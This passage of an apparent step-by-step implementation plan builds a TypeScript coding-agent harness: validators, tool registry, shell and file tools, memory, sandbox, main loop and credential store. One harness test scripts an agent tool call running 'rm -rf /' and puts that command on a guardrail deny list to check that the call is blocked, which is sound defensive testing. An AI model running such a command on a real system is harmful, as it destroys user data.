    expect(updated[1].content).toContain("PASSED");
  });
});
```

- [ ] **Step 2: Run tests to verify they fail**

```bash
npx vitest run src/feedback/type-check.test.ts src/feedback/injector.test.ts
```

- [ ] **Step 3: Write implementations**

Create `src/feedback/type-check.ts`:

```typescript
import type { Validator } from "./validator.js";
import type { ToolResult, ValidationResult, Failure } from "../core/types.js";

const TSC_ERROR_RE = /^(.+?)\((\d+),(\d+)\):\s+error\s+TS(\d+):\s+(.+)$/gm;

export class TypeCheckValidator implements Validator {
  name = "type-check";

  validate(result: ToolResult): ValidationResult {
    const output = result.output;
    const failures: Failure[] = [];

    for (const match of output.matchAll(TSC_ERROR_RE)) {
      failures.push({
        type: "type_error",
        file: match[1],
        line: parseInt(match[2], 10),
        message: `TS${match[4]}: ${match[5]}`,
        severity: "error",
      });
    }

    const passed = failures.length === 0;
    return {
      validator: this.name,
      passed,
      failures,
      summary: passed ? "No type errors" : `${failures.length} type errors: ${failures.map(f=>`${f.file}:${f.line}`).join(", ")}`,
    };
  }
}
```

Create `src/feedback/injector.ts`:

```typescript
import type { ValidationResult, Message } from "../core/types.js";

export class FeedbackInjector {
  inject(results: ValidationResult[], context: Message[]): Message[] {
    const overallPassed = results.every((r) => r.passed);
    const summaries = results.map((r) => r.summary).join("\n");
    const detailLines = results
      .filter((r) => !r.passed)
      .flatMap((r) => r.failures.map((f) => `  ${f.file}${f.line ? `:${f.line}` : ""}: ${f.message}`));

    const content = overallPassed
      ? `[PASSED] ${summaries}`
      : `[FAILED]\n${summaries}\n\nDetails:\n${detailLines.join("\n")}`;

    return [
      ...context,
      { role: "tool" as const, content, toolCallId: "feedback" },
    ];
  }
}
```

- [ ] **Step 4: Run tests**

```bash
npx vitest run src/feedback/type-check.test.ts src/feedback/injector.test.ts
```

Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/feedback/type-check.ts src/feedback/type-check.test.ts src/feedback/injector.ts src/feedback/injector.test.ts
git commit -m "feat(feedback): add TypeCheckValidator + FeedbackInjector"
```

---

### Task 2.7: Validator Pipeline

**Files:**
- Create: `src/feedback/pipeline.ts`
- Test: `src/feedback/pipeline.test.ts`

- [ ] **Step 1: Write the failing test**

Create `src/feedback/pipeline.test.ts`:

```typescript
import { describe, it, expect } from "vitest";
import { ValidatorPipeline } from "./pipeline.js";
import type { Validator } from "./validator.js";
import type { ToolResult, ValidationResult } from "../core/types.js";

const passValidator: Validator = {
  name: "always-pass",
  validate: (_r: ToolResult): ValidationResult => ({ validator: "always-pass", passed: true, failures: [], summary: "ok" }),
};
const failValidator: Validator = {
  name: "always-fail",
  validate: (_r: ToolResult): ValidationResult => ({
    validator: "always-fail", passed: false,
    failures: [{ type: "test", message: "fail", severity: "error" }],
    summary: "fail",
  }),
};

describe("ValidatorPipeline", () => {
  it("runs all validators and aggregates results", async () => {
    const pipeline = new ValidatorPipeline([passValidator, failValidator]);
    const results = await pipeline.run({ success: false, output: "anything" });
    expect(results).toHaveLength(2);
    expect(results[0].passed).toBe(true);
    expect(results[1].passed).toBe(false);
  });

  it("returns empty array for empty pipeline", async () => {
    const pipeline = new ValidatorPipeline([]);
    const results = await pipeline.run({ success: true, output: "" });
    expect(results).toHaveLength(0);
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

```bash
npx vitest run src/feedback/pipeline.test.ts
```

- [ ] **Step 3: Write implementation**

Create `src/feedback/pipeline.ts`:

```typescript
import type { Validator } from "./validator.js";
import type { ToolResult, ValidationResult } from "../core/types.js";

export class ValidatorPipeline {
  constructor(private validators: Validator[]) {}

  async run(result: ToolResult): Promise<ValidationResult[]> {
    return this.validators.map((v) => v.validate(result));
  }
}
```

- [ ] **Step 4: Run test**

```bash
npx vitest run src/feedback/pipeline.test.ts
```

Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/feedback/pipeline.ts src/feedback/pipeline.test.ts
git commit -m "feat(feedback): add ValidatorPipeline for chaining multiple validators"
```

---

### Task 2.8: Tool Registry + Dispatcher

**Files:**
- Create: `src/tools/registry.ts`
- Create: `src/tools/dispatcher.ts`
- Test: `src/tools/dispatcher.test.ts`

- [ ] **Step 1: Write the failing test**

Create `src/tools/dispatcher.test.ts`:

```typescript
import { describe, it, expect } from "vitest";
import { ToolRegistry } from "./registry.js";
import { ToolDispatcher } from "./dispatcher.js";
import type { Tool } from "./registry.js";
import type { ToolCall } from "../core/types.js";

describe("ToolDispatcher", () => {
  const echo: Tool = {
    definition: {
      type: "function",
      function: { name: "echo", description: "echoes input", parameters: { type: "object", properties: { text: { type: "string" } } } },
    },
    execute: async (args) => ({ success: true, output: String(args.text) }),
  };

  const registry = new ToolRegistry();
  registry.register(echo);

  it("dispatches registered tool and returns result", async () => {
    const dispatcher = new ToolDispatcher(registry);
    const call: ToolCall = { id: "1", name: "echo", arguments: { text: "hello" } };
    const result = await dispatcher.execute(call);
    expect(result.success).toBe(true);
    expect(result.output).toBe("hello");
  });

  it("throws for unregistered tool", async () => {
    const dispatcher = new ToolDispatcher(registry);
    const call: ToolCall = { id: "2", name: "nonexistent", arguments: {} };
    await expect(dispatcher.execute(call)).rejects.toThrow(/not found/);
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

```bash
npx vitest run src/tools/dispatcher.test.ts
```

- [ ] **Step 3: Write implementations**

Create `src/tools/registry.ts`:

```typescript
import type { ToolDef, ToolResult } from "../core/types.js";

export interface Tool {
  definition: ToolDef;
  execute(args: Record<string, unknown>): Promise<ToolResult>;
}

export class ToolRegistry {
  private tools = new Map<string, Tool>();

  register(tool: Tool): void {
    this.tools.set(tool.definition.function.name, tool);
  }

  get(name: string): Tool {
    const tool = this.tools.get(name);
    if (!tool) throw new Error(`Tool not found: ${name}`);
    return tool;
  }

  list(): ToolDef[] {
    return Array.from(this.tools.values()).map((t) => t.definition);
  }
}
```

Create `src/tools/dispatcher.ts`:

```typescript
import type { ToolRegistry } from "./registry.js";
import type { ToolCall, ToolResult } from "../core/types.js";

export class ToolDispatcher {
  constructor(private registry: ToolRegistry) {}

  async execute(call: ToolCall): Promise<ToolResult> {
    const tool = this.registry.get(call.name);
    return tool.execute(call.arguments);
  }
}
```

- [ ] **Step 4: Run test**

```bash
npx vitest run src/tools/dispatcher.test.ts
```

Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/tools/registry.ts src/tools/dispatcher.ts src/tools/dispatcher.test.ts
git commit -m "feat: add ToolRegistry + ToolDispatcher"
```

---

### Task 2.9: Built-in Tools (read_file, write_file, shell)

**Files:**
- Create: `src/tools/read-file.ts`
- Create: `src/tools/write-file.ts`
- Create: `src/tools/shell.ts`
- Create: `src/tools/run-tests.ts`
- Test: `src/tools/builtin.test.ts`

- [ ] **Step 1: Write the failing test**

Create `src/tools/builtin.test.ts`:

```typescript
import { describe, it, expect } from "vitest";
import { writeFileSync, unlinkSync, mkdirSync, existsSync, readFileSync } from "fs";
import { ReadFileTool } from "./read-file.js";
import { WriteFileTool } from "./write-file.js";
import { ShellTool } from "./shell.js";
import { RunTestsTool } from "./run-tests.js";

describe("built-in tools", () => {
  describe("ReadFileTool", () => {
    it("reads existing file", async () => {
      writeFileSync("/tmp/test-read.txt", "hello world");
      const tool = new ReadFileTool();
      const result = await tool.execute({ path: "/tmp/test-read.txt" });
      expect(result.success).toBe(true);
      expect(result.output).toBe("hello world");
      unlinkSync("/tmp/test-read.txt");
    });

    it("returns error for missing file", async () => {
      const tool = new ReadFileTool();
      const result = await tool.execute({ path: "/tmp/nonexistent-xyz.txt" });
      expect(result.success).toBe(false);
    });
  });

  describe("WriteFileTool", () => {
    const tmp = "/tmp/test-write.txt";

    it("writes content to file", async () => {
      const tool = new WriteFileTool();
      const result = await tool.execute({ path: tmp, content: "new content" });
      expect(result.success).toBe(true);
      expect(readFileSync(tmp, "utf-8")).toBe("new content");
      unlinkSync(tmp);
    });
  });

  describe("ShellTool", () => {
    it("runs command and captures output", async () => {
      const tool = new ShellTool();
      const result = await tool.execute({ command: "echo hello" });
      expect(result.success).toBe(true);
      expect(result.output).toContain("hello");
    });

    it("captures stderr on failure", async () => {
      const tool = new ShellTool();
      const result = await tool.execute({ command: "nonexistent-command-xyz 2>&1" });
      expect(result.success).toBe(false);
    }, 10000);
  });

  describe("RunTestsTool", () => {
    it("returns failure when test command fails", async () => {
      const tool = new RunTestsTool();
      const result = await tool.execute({ command: "npm test -- --nonexistent 2>&1" });
      expect(result.success).toBe(false);
    }, 30000);
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

```bash
npx vitest run src/tools/builtin.test.ts
```

- [ ] **Step 3: Write implementations**

Create `src/tools/read-file.ts`:

```typescript
import type { Tool } from "./registry.js";
import { readFileSync } from "fs";

export class ReadFileTool implements Tool {
  definition = {
    type: "function" as const,
    function: {
      name: "read_file",
      description: "Read the contents of a file",
      parameters: { type: "object", properties: { path: { type: "string", description: "File path" } }, required: ["path"] },
    },
  };

  async execute(args: Record<string, unknown>) {
    try {
      const content = readFileSync(String(args.path), "utf-8");
      return { success: true, output: content };
    } catch (e: any) {
      return { success: false, output: `Error: ${e.message}` };
    }
  }
}
```

Create `src/tools/write-file.ts`:

```typescript
import type { Tool } from "./registry.js";
import { writeFileSync, mkdirSync, existsSync } from "fs";
import { dirname } from "path";

export class WriteFileTool implements Tool {
  definition = {
    type: "function" as const,
    function: {
      name: "write_file",
      description: "Write content to a file (creates if not exists)",
      parameters: { type: "object", properties: { path: { type: "string" }, content: { type: "string" } }, required: ["path", "content"] },
    },
  };

  async execute(args: Record<string, unknown>) {
    try {
      const dir = dirname(String(args.path));
      if (!existsSync(dir)) mkdirSync(dir, { recursive: true });
      writeFileSync(String(args.path), String(args.content), "utf-8");
      return { success: true, output: `Wrote ${String(args.content).length} bytes to ${args.path}` };
    } catch (e: any) {
      return { success: false, output: `Error: ${e.message}` };
    }
  }
}
```

Create `src/tools/shell.ts`:

```typescript
import type { Tool } from "./registry.js";
import { execSync } from "child_process";

export class ShellTool implements Tool {
  definition = {
    type: "function" as const,
    function: {
      name: "shell",
      description: "Execute a shell command",
      parameters: { type: "object", properties: { command: { type: "string", description: "Shell command to run" } }, required: ["command"] },
    },
  };

  async execute(args: Record<string, unknown>) {
    try {
      const output = execSync(String(args.command), { encoding: "utf-8", timeout: 30000, maxBuffer: 10 * 1024 * 1024 });
      return { success: true, output };
    } catch (e: any) {
      return { success: false, output: `Exit ${e.status}: ${e.stderr ?? e.message}` };
    }
  }
}
```

Create `src/tools/run-tests.ts`:

```typescript
import type { Tool } from "./registry.js";
import { execSync } from "child_process";

export class RunTestsTool implements Tool {
  definition = {
    type: "function" as const,
    function: {
      name: "run_tests",
      description: "Run the project test suite",
      parameters: { type: "object", properties: { command: { type: "string", description: "Test command, e.g. 'npm test'" } }, required: ["command"] },
    },
  };

  async execute(args: Record<string, unknown>) {
    try {
      const cmd = String(args.command ?? "npm test");
      const output = execSync(cmd, { encoding: "utf-8", timeout: 120000, maxBuffer: 10 * 1024 * 1024 });
      return { success: true, output };
    } catch (e: any) {
      return { success: false, output: e.stdout ?? e.stderr ?? e.message };
    }
  }
}
```

- [ ] **Step 4: Run test**

```bash
npx vitest run src/tools/builtin.test.ts
```

- [ ] **Step 5: Commit**

```bash
git add src/tools/read-file.ts src/tools/write-file.ts src/tools/shell.ts src/tools/run-tests.ts src/tools/builtin.test.ts
git commit -m "feat: add built-in tools (read_file, write_file, shell, run_tests)"
```

---

## Phase 3: Memory, Sandbox

### Task 3.1: Memory — Session & Context Builder

**Files:**
- Create: `src/memory/context.ts`
- Create: `src/memory/session.ts`
- Create: `src/memory/storage.ts`
- Test: `src/memory/context.test.ts`

- [ ] **Step 1: Write the failing test**

Create `src/memory/context.test.ts`:

```typescript
import { describe, it, expect } from "vitest";
import { ContextBuilder } from "./context.js";
import { Session } from "./session.js";
import type { Message, ToolDef } from "../core/types.js";

describe("ContextBuilder", () => {
  it("builds context with system prompt, history, and tools", () => {
    const session = new Session();
    session.add({ role: "user", content: "fix the bug" });
    session.add({ role: "assistant", content: "ok" });

    const tools: ToolDef[] = [
      { type: "function", function: { name: "read_file", description: "", parameters: {} } },
    ];

    const builder = new ContextBuilder({ systemPrompt: "You are a coding agent.", maxHistoryTokens: 8000 });
    const ctx = builder.build(session, tools);

    expect(ctx.messages).toHaveLength(3); // system + user + assistant
    expect(ctx.messages[0].role).toBe("system");
    expect(ctx.messages[0].content).toBe("You are a coding agent.");
    expect(ctx.tools).toEqual(tools);
  });

  it("trims history when exceeds token budget", () => {
    const session = new Session();
    // Add 100 long messages
    for (let i = 0; i < 100; i++) {
      session.add({ role: "user", content: "x".repeat(100) });
      session.add({ role: "assistant", content: "y".repeat(100) });
    }
    const builder = new ContextBuilder({ systemPrompt: "Test", maxHistoryTokens: 1000 });
    const ctx = builder.build(session, []);
    // Should have trimmed — system + subset of history only
    expect(ctx.messages.length).toBeLessThan(200);
  });
});
```

- [ ] **Step 2: Write implementations**

Create `src/memory/session.ts`:

```typescript
import type { Message } from "../core/types.js";

export class Session {
  id = crypto.randomUUID?.() ?? Math.random().toString(36);
  messages: Message[] = [];
  steps = 0;
  createdAt = new Date();

  add(msg: Message): void {
    this.messages.push(msg);
  }

  addToolResult(toolCallId: string, output: string): void {
    this.messages.push({ role: "tool", content: output, toolCallId });
  }
}
```

Create `src/memory/context.ts`:

```typescript
import type { Session } from "./session.js";
import type { Message, ToolDef } from "../core/types.js";

export interface ContextConfig {
  systemPrompt: string;
  maxHistoryTokens: number;
}

export interface AgentContext {
  messages: Message[];
  tools: ToolDef[];
}

export class ContextBuilder {
  constructor(private config: ContextConfig) {}

  build(session: Session, tools: ToolDef[]): AgentContext {
    const systemMsg: Message = { role: "system", content: this.config.systemPrompt };
    const history = this.trimHistory(session.messages);
    return { messages: [systemMsg, ...history], tools };
  }

  private trimHistory(messages: Message[]): Message[] {
    let tokens = 0;
    const result: Message[] = [];

    for (let i = messages.length - 1; i >= 0; i--) {
      const estimated = this.estimateTokens(messages[i].content);
      if (tokens + estimated > this.config.maxHistoryTokens) break;
      tokens += estimated;
      result.unshift(messages[i]);
    }
    return result;
  }

  private estimateTokens(text: string): number {
    return Math.ceil(text.length / 4); // rough: ~4 chars per token
  }
}
```

Create `src/memory/storage.ts`:

```typescript
import { existsSync, readFileSync, writeFileSync, mkdirSync } from "fs";
import { dirname } from "path";

export interface ProjectMemory {
  conventions: string[];
  decisions: { description: string; reason: string; timestamp: string }[];
  lastUpdated: string;
}

export class MemoryStorage {
  constructor(private storePath: string) {}

  async load(projectPath: string): Promise<ProjectMemory> {
    const file = this.memoryFile(projectPath);
    if (!existsSync(file)) return { conventions: [], decisions: [], lastUpdated: new Date().toISOString() };
    return JSON.parse(readFileSync(file, "utf-8"));
  }

  async save(projectPath: string, memory: ProjectMemory): Promise<void> {
    const file = this.memoryFile(projectPath);
    const dir = dirname(file);
    if (!existsSync(dir)) mkdirSync(dir, { recursive: true });
    memory.lastUpdated = new Date().toISOString();
    writeFileSync(file, JSON.stringify(memory, null, 2), "utf-8");
  }

  private memoryFile(projectPath: string): string {
    const safe = Buffer.from(projectPath).toString("base64").replace(/[/+=]/g, "_");
    return `${this.storePath}/${safe}.json`;
  }
}
```

- [ ] **Step 3: Run test**

```bash
npx vitest run src/memory/context.test.ts
```

- [ ] **Step 4: Commit**

```bash
git add src/memory/context.ts src/memory/session.ts src/memory/storage.ts src/memory/context.test.ts
git commit -m "feat: add memory module (Session, ContextBuilder, MemoryStorage)"
```

---

### Task 3.2: Sandbox Executor

**Files:**
- Create: `src/sandbox/executor.ts`
- Create: `src/sandbox/direct.ts`
- Test: `src/sandbox/direct.test.ts`

- [ ] **Step 1: Write the failing test**

Create `src/sandbox/direct.test.ts`:

```typescript
import { describe, it, expect } from "vitest";
import { DirectExecutor } from "./direct.js";

describe("DirectExecutor", () => {
  it("runs echo command", async () => {
    const exec = new DirectExecutor();
    const result = await exec.run("echo test123");
    expect(result.success).toBe(true);
    expect(result.output).toContain("test123");
  });

  it("captures failure for bad command", async () => {
    const exec = new DirectExecutor();
    const result = await exec.run("nonexistentcmdxyz 2>&1");
    expect(result.success).toBe(false);
  });
});
```

- [ ] **Step 2: Write implementations**

Create `src/sandbox/executor.ts`:

```typescript
import type { ToolResult } from "../core/types.js";

export interface SandboxExecutor {
  run(command: string): Promise<ToolResult>;
}
```

Create `src/sandbox/direct.ts`:

```typescript
import type { SandboxExecutor } from "./executor.js";
import type { ToolResult } from "../core/types.js";
import { execSync } from "child_process";

export class DirectExecutor implements SandboxExecutor {
  async run(command: string): Promise<ToolResult> {
    try {
      const output = execSync(command, { encoding: "utf-8", timeout: 30000, maxBuffer: 10 * 1024 * 1024 });
      return { success: true, output };
    } catch (e: any) {
      return { success: false, output: e.stderr ?? e.stdout ?? e.message };
    }
  }
}
```

- [ ] **Step 3: Run test**

```bash
npx vitest run src/sandbox/direct.test.ts
```

Expected: PASS.

- [ ] **Step 4: Commit**

```bash
git add src/sandbox/executor.ts src/sandbox/direct.ts src/sandbox/direct.test.ts
git commit -m "feat: add SandboxExecutor interface + DirectExecutor"
```

---

## Phase 4: Core Loop (Integration)

### Task 4.1: Harness Factory + Main Loop

**Files:**
- Create: `src/core/harness.ts`
- Test: `src/core/harness.test.ts`

- [ ] **Step 1: Write the failing test (mechanism demo — guardrail + feedback)**

Create `src/core/harness.test.ts`:

```typescript
import { describe, it, expect } from "vitest";
import { createHarness } from "./harness.js";
import { MockLLMProvider } from "../llm/mock.js";
import { ToolRegistry, ToolDispatcher } from "../tools/index.js";
import { Guardrail } from "../guard/guardrail.js";
import { Permissions } from "../guard/permissions.js";
import { HITL } from "../guard/hitl.js";
import { TestResultValidator } from "../feedback/test-result.js";
import { FeedbackInjector } from "../feedback/injector.js";
import { ValidatorPipeline } from "../feedback/pipeline.js";
import { ContextBuilder } from "../memory/context.js";
import { Session } from "../memory/session.js";
import type { LLMResponse } from "./types.js";

describe("Harness", () => {
  const systemPrompt = "You are a coding agent.";

  it("completes a simple task with mock LLM", async () => {
    const mockScript: LLMResponse[] = [
      { done: false, toolCalls: [{ id: "1", name: "shell", arguments: { command: "echo hello" } }] },
      { done: true, text: "Done!" },
    ];

    const harness = createHarness({
      llm: new MockLLMProvider(mockScript),
      guardrail: new Guardrail([], []),
      permissions: new Permissions({ tools: { shell: "allow" } }),
      hitl: new HITL({ terminal: async () => true }),
      dispatcher: makeEchoDispatcher(),
      validators: new ValidatorPipeline([]),
      injector: new FeedbackInjector(),
      context: new ContextBuilder({ systemPrompt, maxHistoryTokens: 8000 }),
      maxSteps: 10,
    });

    const result = await harness.run("say hello");
    expect(result.success).toBe(true);
    expect(result.text).toBe("Done!");
    expect(result.steps).toBe(2);
  });

  it("guardrail blocks dangerous command (mechanism demo ①)", async () => {
    const mockScript: LLMResponse[] = [
      { done: false, toolCalls: [{ id: "1", name: "shell", arguments: { command: "rm -rf /" } }] },
      { done: true, text: "Blocked, can't do that." },
    ];

    const harness = createHarness({
      llm: new MockLLMProvider(mockScript),
      guardrail: new Guardrail(["rm -rf /"], []),
      permissions: new Permissions({ tools: { shell: "allow" } }),
      hitl: new HITL({ terminal: async () => false }),
      dispatcher: makeEchoDispatcher(),
      validators: new ValidatorPipeline([]),
      injector: new FeedbackInjector(),
      context: new ContextBuilder({ systemPrompt, maxHistoryTokens: 8000 }),
      maxSteps: 10,
    });

    const result = await harness.run("delete everything");
    expect(result.steps).toBeGreaterThan(0);
    // First step's tool call should be blocked
    const firstStepToolCall = result.steps[0]?.toolCalls?.[0];
    expect(firstStepToolCall?.blocked).toBe(true);
    expect(firstStepToolCall?.blockReason).toContain("rm -rf /");
  });

  it("feedback loop injects test failure and agent gets structured feedback (mechanism demo ②)", async () => {
    const failOutput = `
 FAIL  src/auth.test.ts > login > returns 200
 ❯ src/auth.test.ts:42:25
Tests  0 passed | 1 failed (1)
`;
    const mockScript: LLMResponse[] = [
      { done: false, toolCalls: [{ id: "1", name: "shell", arguments: { command: "npm test" } }] },
      { done: false, toolCalls: [{ id: "2", name: "read_file", arguments: { path: "src/auth.test.ts" } }] },
      { done: true, text: "Fixed the failing test." },
    ];

    const harness = createHarness({
      llm: new MockLLMProvider(mockScript),
      guardrail: new Guardrail([], []),
      permissions: new Permissions({ tools: { shell: "allow", read_file: "allow" } }),
      hitl: new HITL({ terminal: async () => true }),
      dispatcher: makeFixedDispatcher(failOutput),
      validators: new ValidatorPipeline([new TestResultValidator()]),
      injector: new FeedbackInjector(),
      context: new ContextBuilder({ systemPrompt, maxHistoryTokens: 8000 }),
      maxSteps: 10,
    });

    const result = await harness.run("fix failing tests");
    expect(result.success).toBe(true);
    // Feedback should have been injected after the test result
    const feedbackMessages = result.context.filter((m) => m.role === "tool" && m.toolCallId === "feedback");
    expect(feedbackMessages.length).toBeGreaterThan(0);
    expect(feedbackMessages[0].content).toContain("FAILED");
    expect(feedbackMessages[0].content).toContain("src/auth.test.ts:42");
  });
});

// Test helpers
function makeEchoDispatcher() {
  const registry = new ToolRegistry();
  registry.register({
    definition: { type: "function", function: { name: "shell", description: "", parameters: {} } },
    execute: async (args) => ({ success: true, output: String(args.command ?? "") }),
  });
  registry.register({
    definition: { type: "function", function: { name: "read_file", description: "", parameters: {} } },
    execute: async () => ({ success: true, output: "file content" }),
  });
  return new ToolDispatcher(registry);
}

function makeFixedDispatcher(output: string) {
  const registry = new ToolRegistry();
  registry.register({
    definition: { type: "function", function: { name: "shell", description: "", parameters: {} } },
    execute: async () => ({ success: false, output }),
  });
  registry.register({
    definition: { type: "function", function: { name: "read_file", description: "", parameters: {} } },
    execute: async () => ({ success: true, output: "file content" }),
  });
  return new ToolDispatcher(registry);
}
```

- [ ] **Step 2: Run test to verify it fails**

```bash
npx vitest run src/core/harness.test.ts
```

- [ ] **Step 3: Write harness implementation**

Create `src/tools/index.ts`:

```typescript
export { ToolRegistry, type Tool } from "./registry.js";
export { ToolDispatcher } from "./dispatcher.js";
export { ReadFileTool } from "./read-file.js";
export { WriteFileTool } from "./write-file.js";
export { ShellTool } from "./shell.js";
export { RunTestsTool } from "./run-tests.js";
```

Create `src/core/harness.ts`:

```typescript
import type { LLMProvider } from "../llm/provider.js";
import type { ToolDispatcher } from "../tools/dispatcher.js";
import type { Guardrail } from "../guard/guardrail.js";
import type { Permissions } from "../guard/permissions.js";
import type { HITL } from "../guard/hitl.js";
import type { ValidatorPipeline } from "../feedback/pipeline.js";
import type { FeedbackInjector } from "../feedback/injector.js";
import type { ContextBuilder } from "../memory/context.js";
import type { Session } from "../memory/session.js";
import type { Message, ToolCall } from "./types.js";

export interface HarnessConfig {
  llm: LLMProvider;
  guardrail: Guardrail;
  permissions: Permissions;
  hitl: HITL;
  dispatcher: ToolDispatcher;
  validators: ValidatorPipeline;
  injector: FeedbackInjector;
  context: ContextBuilder;
  maxSteps: number;
}

export interface HarnessResult {
  success: boolean;
  text?: string;
  steps: StepRecord[];
  context: Message[];
}

export interface StepRecord {
  step: number;
  toolCalls?: ToolCall[];
}

export function createHarness(config: HarnessConfig) {
  return {
    async run(task: string): Promise<HarnessResult> {
      const session = new Session();
      session.add({ role: "user", content: task });
      const steps: StepRecord[] = [];

      for (let i = 0; i < config.maxSteps; i++) {
        const ctx = config.context.build(session, config.dispatcher["registry"]?.list() ?? []);
        const response = await config.llm.complete(ctx.messages, ctx.tools);

        if (response.done) {
          // Inject feedback on final result
          const finalCtx = config.injector.inject([], ctx.messages);
          return { success: true, text: response.text, steps, context: finalCtx };
        }

        const stepRecord: StepRecord = { step: i + 1, toolCalls: [] };

        for (const tc of response.toolCalls ?? []) {
          // Guardrail
          const guard = config.guardrail.check(tc);
          if (guard.action === "deny") {
            tc.blocked = true;
            tc.blockReason = guard.reason;
            session.addToolResult(tc.id, `[BLOCKED] ${guard.reason}`);
            stepRecord.toolCalls!.push(tc);
            continue;
          }
          if (guard.action === "ask") {
            const approved = await config.hitl.requestApproval(guard);
            if (!approved) {
              tc.blocked = true;
              tc.blockReason = "User denied approval";
              session.addToolResult(tc.id, "[DENIED] User rejected this action");
              stepRecord.toolCalls!.push(tc);
              continue;
            }
          }

          // Permissions
          if (!config.permissions.allows(tc.name, tc.arguments)) {
            tc.blocked = true;
            tc.blockReason = "Permission denied";
            session.addToolResult(tc.id, "[PERMISSION DENIED]");
            stepRecord.toolCalls!.push(tc);
            continue;
          }

          // Execute
          const toolResult = await config.dispatcher.execute(tc);

          // Feedback validation (deep contribution)
          const validations = await config.validators.run(toolResult);
          if (validations.length > 0) {
            const enrichedOutput = toolResult.output + "\n" +
              validations.map((v) => `[${v.validator}] ${v.summary}`).join("\n");
            toolResult.output = enrichedOutput;
            config.injector.inject(validations, session.messages);
          }

          tc.result = toolResult;
          session.addToolResult(tc.id, toolResult.output);
          stepRecord.toolCalls!.push(tc);
        }

        steps.push(stepRecord);
      }

      return { success: false, steps, context: session.messages };
    },
  };
}
```

- [ ] **Step 4: Run test**

```bash
npx vitest run src/core/harness.test.ts
```

- [ ] **Step 5: Fix issues, run again, commit**

```bash
git add src/core/harness.ts src/core/harness.test.ts src/tools/index.ts
git commit -m "feat: add harness factory with full ReAct loop, guardrail, feedback integration"
```

---

## Phase 5: Credentials

### Task 5.1: Credential Store

**Files:**
- Create: `src/config/credentials.ts`
- Test: `src/config/credentials.test.ts`

- [ ] **Step 1: Write the failing test**

Create `src/config/credentials.test.ts`:

```typescript
import { describe, it, expect } from "vitest";
import { CredentialStore } from "./credentials.js";

describe("CredentialStore", () => {
  it("stores and retrieves credentials in memory (mock keychain)", async () => {
    const store = new CredentialStore({ useMock: true });
    await store.set("api-key", "sk-test123");
    const val = await store.get("api-key");
    expect(val).toBe("sk-test123");
  });

  it("returns null for missing key", async () => {
    const store = new CredentialStore({ useMock: true });
    expect(await store.get("nonexistent")).toBeNull();
  });

  it("clears a stored key", async () => {
    const store = new CredentialStore({ useMock: true });
    await store.set("api-key", "sk-test");
    await store.clear("api-key");
    expect(await store.get("api-key")).toBeNull();
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

```bash
npx vitest run src/config/credentials.test.ts
```

- [ ] **Step 3: Write implementation**

Create `src/config/credentials.ts`:

```typescript
export class CredentialStore {
  private mockStore = new Map<string, string>();
  private useMock: boolean;

  constructor(opts: { useMock: boolean }) {
    this.useMock = opts.useMock;
  }

  async get(service: string): Promise<string | null> {
    if (this.useMock) return this.mockStore.get(service) ?? null;
    // Real: use OS keychain via keytar
    try {
      const keytar = await import("keytar");
      return keytar.getPassword("njuse-agent", service);
    } catch {
      return null;
    }
  }

  async set(service: string, value: string): Promise<void> {
    if (this.useMock) {
      this.mockStore.set(service, value);
      return;
    }
    try {
      const keytar = await import("keytar");
      await keytar.setPassword("njuse-agent", service, value);
    } catch (e) {
      throw new Error(`Failed to store credential: ${e}`);
    }
  }

  async clear(service: string): Promise<void> {
    if (this.useMock) {
      this.mockStore.delete(service);
      return;
    }
    try {
      const keytar = await import("keytar");
      await keytar.deletePassword("njuse-agent", service);
    } catch (e) {
      throw new Error(`Failed to clear credential: ${e}`);
    }
  }
}
```

- [ ] **Step 4: Run test**

```bash
npm install keytar 2>/dev/null || echo "keytar optional — mock works without it"
npx vitest run src/config/credentials.test.ts
```

Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/config/credentials.ts src/config/credentials.test.ts
git commit -m "feat: add CredentialStore with mock and keytar backends"
```

---

## Phase 6: CLI & WebUI

### Task 6.1: CLI

**Files:**
- Create: `src/cli/index.ts`
- Create: `src/cli/interactive.ts`

- [ ] **Step 1: Install CLI dependencies**

```bash
npm install commander inquirer
npm install -D @types/inquirer
```

- [ ] **Step 2: Write CLI entry**

Create `src/cli/index.ts`:

```typescript
#!/usr/bin/env node
import { Command } from "commander";
import { runAgent } from "./interactive.js";

const program = new Command();

program
  .name("njuse-agent")
  .description("A transparent, testable Coding Agent Harness")
  .version("0.1.0");

program
  .command("run <task...>")
  .description("Run the agent with a coding task")
  .option("-c, --config <path>", "Config file path", "agent.yaml")
  .action(async (taskParts: string[], opts: { config: string }) => {
    const task = taskParts.join(" ");
    await runAgent(task, opts.config);
  });

program
  .command("serve")
  .description("Start WebUI server")
  .option("-p, --port <port>", "Port", "3000")
  .action(async (opts: { port: string }) => {
    const { startServer } = await import("../webui/server.js");
    await startServer(parseInt(opts.port, 10));
  });

program
  .command("setup")
  .description("Set up API key securely")
  .action(async () => {
    const { setupCredentials } = await import("./interactive.js");
    await setupCredentials();
  });

program
  .command("status")
  .description("Check credential status")
  .action(async () => {
    const { showStatus } = await import("./interactive.js");
    await showStatus();
  });

program
  .command("clear")
  .description("Clear stored credentials")
  .action(async () => {
    const { clearCredentials } = await import("./interactive.js");
    await clearCredentials();
  });

program.parse();
```

- [ ] **Step 3: Write interactive module**

Create `src/cli/interactive.ts`:

```typescript
import inquirer from "inquirer";
import { CredentialStore } from "../config/credentials.js";
import { loadConfig } from "../config/loader.js";
import { createHarness } from "../core/harness.js";
import { DeepSeekProvider } from "../llm/deepseek.js";
import { ToolRegistry, ToolDispatcher, ReadFileTool, WriteFileTool, ShellTool, RunTestsTool } from "../tools/index.js";
import { Guardrail } from "../guard/guardrail.js";
import { Permissions } from "../guard/permissions.js";
import { HITL } from "../guard/hitl.js";
import { TestResultValidator } from "../feedback/test-result.js";
import { LintResultValidator } from "../feedback/lint-result.js";
import { TypeCheckValidator } from "../feedback/type-check.js";
import { FeedbackInjector } from "../feedback/injector.js";
import { ValidatorPipeline } from "../feedback/pipeline.js";
import { ContextBuilder } from "../memory/context.js";

async function getCredentialStore(): Promise<CredentialStore> {
  return new CredentialStore({ useMock: false });
}

export async function setupCredentials(): Promise<void> {
  const store = await getCredentialStore();
  const { apiKey } = await inquirer.prompt([{
